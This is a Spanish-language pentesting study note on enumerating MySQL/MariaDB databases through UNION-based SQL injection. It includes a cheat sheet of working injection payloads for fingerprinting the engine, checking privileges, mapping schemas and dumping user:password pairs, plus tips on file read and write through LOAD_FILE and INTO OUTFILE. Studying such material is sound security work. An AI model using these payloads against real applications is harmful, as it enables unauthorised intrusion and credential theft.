---
tags:
  - webapp
  - sqli
  - enum
---
## Conceptos Clave (TL;DR)

* La enumeración de base de datos es el proceso de descubrir, vía SQLi, qué datos hay disponibles: versión del motor, usuario actual, privilegios, bases de datos, tablas y columnas.
* Se apoya en la base de datos de metadatos `information_schema`, estándar en MySQL/MariaDB.
* Conocer el usuario y sus privilegios (`user()`, `super_priv`, `file_priv`) indica si será posible leer/escribir archivos o pivotar a RCE.
* El objetivo final es localizar las tablas sensibles (credenciales, tokens) para su exfiltración.

## Herramientas Clave

* **Burp Repeater**: Iterar consultas de enumeración.

## Metodología Paso a Paso

### Fase 1: Fingerprint del motor
Obtener versión y usuario actual para confirmar el dialecto y el nivel de acceso.

### Fase 2: Privilegios del usuario
Comprobar si el usuario es `root`/admin y si tiene `FILE` (lectura/escritura de archivos) consultando `information_schema.user_privileges` o `mysql.user`.

### Fase 3: Mapear esquema
Enumerar bases de datos → tablas → columnas de forma descendente hasta ubicar los datos objetivo.

## Cheat Sheet de Comandos

```sql
-- FINGERPRINT
' UNION SELECT 1,@@version,3-- -           -- versión
' UNION SELECT 1,database(),3-- -          -- BD actual
' UNION SELECT 1,user(),3-- -              -- usuario actual
' UNION SELECT 1,@@hostname,3-- -          -- hostname

-- PRIVILEGIOS DEL USUARIO
' UNION SELECT 1,grantee,privilege_type FROM information_schema.user_privileges-- -
' UNION SELECT 1,super_priv,2 FROM mysql.user WHERE user='root'-- -   -- ¿es superusuario?

-- MAPEO DEL ESQUEMA
' UNION SELECT 1,schema_name,3 FROM information_schema.schemata-- -
' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -

-- VOLCADO FINAL
' UNION SELECT 1,GROUP_CONCAT(user,':',pass),3 FROM users-- -
```

## "Gotchas" y Troubleshooting

* **FILE privilege**: Si `file_priv=Y` o el grantee tiene `FILE`, se puede intentar `LOAD_FILE()` (lectura) e `INTO OUTFILE` (escritura).
* **database() vacío**: Si `database()` devuelve NULL, la conexión no tiene BD seleccionada; enumerar `schemata` directamente.
* **Enumeración ordenada**: Ir de arriba (schemata) a abajo (columns) evita adivinar nombres; nunca asumir el nombre de la tabla de credenciales.
